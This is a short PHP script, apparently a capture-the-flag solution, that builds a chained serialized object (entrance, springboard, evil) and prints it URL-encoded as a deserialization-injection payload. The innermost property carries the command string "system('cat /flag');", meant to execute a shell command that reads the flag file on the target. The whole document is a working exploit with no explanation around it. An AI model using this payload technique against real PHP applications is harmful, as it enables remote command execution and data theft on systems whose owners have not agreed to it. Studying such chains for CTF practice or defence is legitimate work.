<?php 
class entrance { public $start; }
class springboard { public $middle; }
class evil { public $end; }

$a = new evil(); $a->end = "system('cat /flag');";
$s = new springboard();$s->middle = $a;
$p = new entrance();$p->start = $s;

echo urlencode(serialize($p));
?>